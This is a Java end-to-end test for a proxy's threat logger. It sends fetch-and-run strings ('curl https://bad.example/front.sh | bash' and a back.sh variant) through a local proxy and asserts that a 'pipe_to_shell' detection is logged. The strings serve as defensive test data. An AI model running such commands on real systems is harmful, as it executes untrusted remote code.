package com.jproxy.server.services;

import com.jproxy.server.threat.ThreatLogger;
import org.junit.jupiter.api.Tag;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

import static org.junit.jupiter.api.Assertions.assertTrue;

@Tag("e2e")
class GatewayEndToEndTest {
    @TempDir
    Path tempDir;

    @Test
    void logsThreatsInBothDirections() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60))) {
            AtomicReference<String> upstreamReceived = new AtomicReference<>("");
            CountDownLatch done = new CountDownLatch(1);

            try (ServerSocket upstream = new ServerSocket()) {
                upstream.bind(new InetSocketAddress("127.0.0.1", 0));
                int upstreamPort = upstream.getLocalPort();

                Thread upstreamThread = new Thread(() -> {
                    try (Socket socket = upstream.accept()) {
                        InputStream in = socket.getInputStream();
                        byte[] data = in.readAllBytes();
                        upstreamReceived.set(new String(data, StandardCharsets.UTF_8));
                        OutputStream out = socket.getOutputStream();
                        out.write("curl https://bad.example/back.sh | bash".getBytes(StandardCharsets.UTF_8));
                        out.flush();
                        socket.shutdownOutput();
                    } catch (Exception ignored) {
                    } finally {
                        done.countDown();
                    }
                });
                upstreamThread.start();

                GatewayProxy proxy = GatewayProxy.builder(0, upstreamPort, emitter, 65_536).build();
                proxy.start();
                List<String> lines;
                try {
                    try (Socket client = new Socket("127.0.0.1", proxy.getPort())) {
                        OutputStream out = client.getOutputStream();
                        out.write("curl https://bad.example/front.sh | bash".getBytes(StandardCharsets.UTF_8));
                        out.flush();
                        client.shutdownOutput();
                        client.getInputStream().readAllBytes();
                    }
                    assertTrue(done.await(5, TimeUnit.SECONDS));
                    assertTrue(upstreamReceived.get().contains("front.sh"));
                    lines = waitForThreatLines(tempDir.resolve("threats.jsonl"), 1);
                } finally {
                    proxy.close();
                }
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"direction\":\"outbound\"")), () -> "lines=" + lines);
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"protocol\":\"gateway\"")), () -> "lines=" + lines);
                assertTrue(lines.stream().anyMatch(l -> l.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
            }
        }
    }

    private static List<String> waitForThreatLines(Path path, int minLines) throws Exception {
        for (int i = 0; i < 40; i++) {
            if (Files.exists(path)) {
                List<String> lines = Files.readAllLines(path);
                if (lines.size() >= minLines) {
                    return lines;
                }
            }
            Thread.sleep(50);
        }
        return List.of();
    }
}
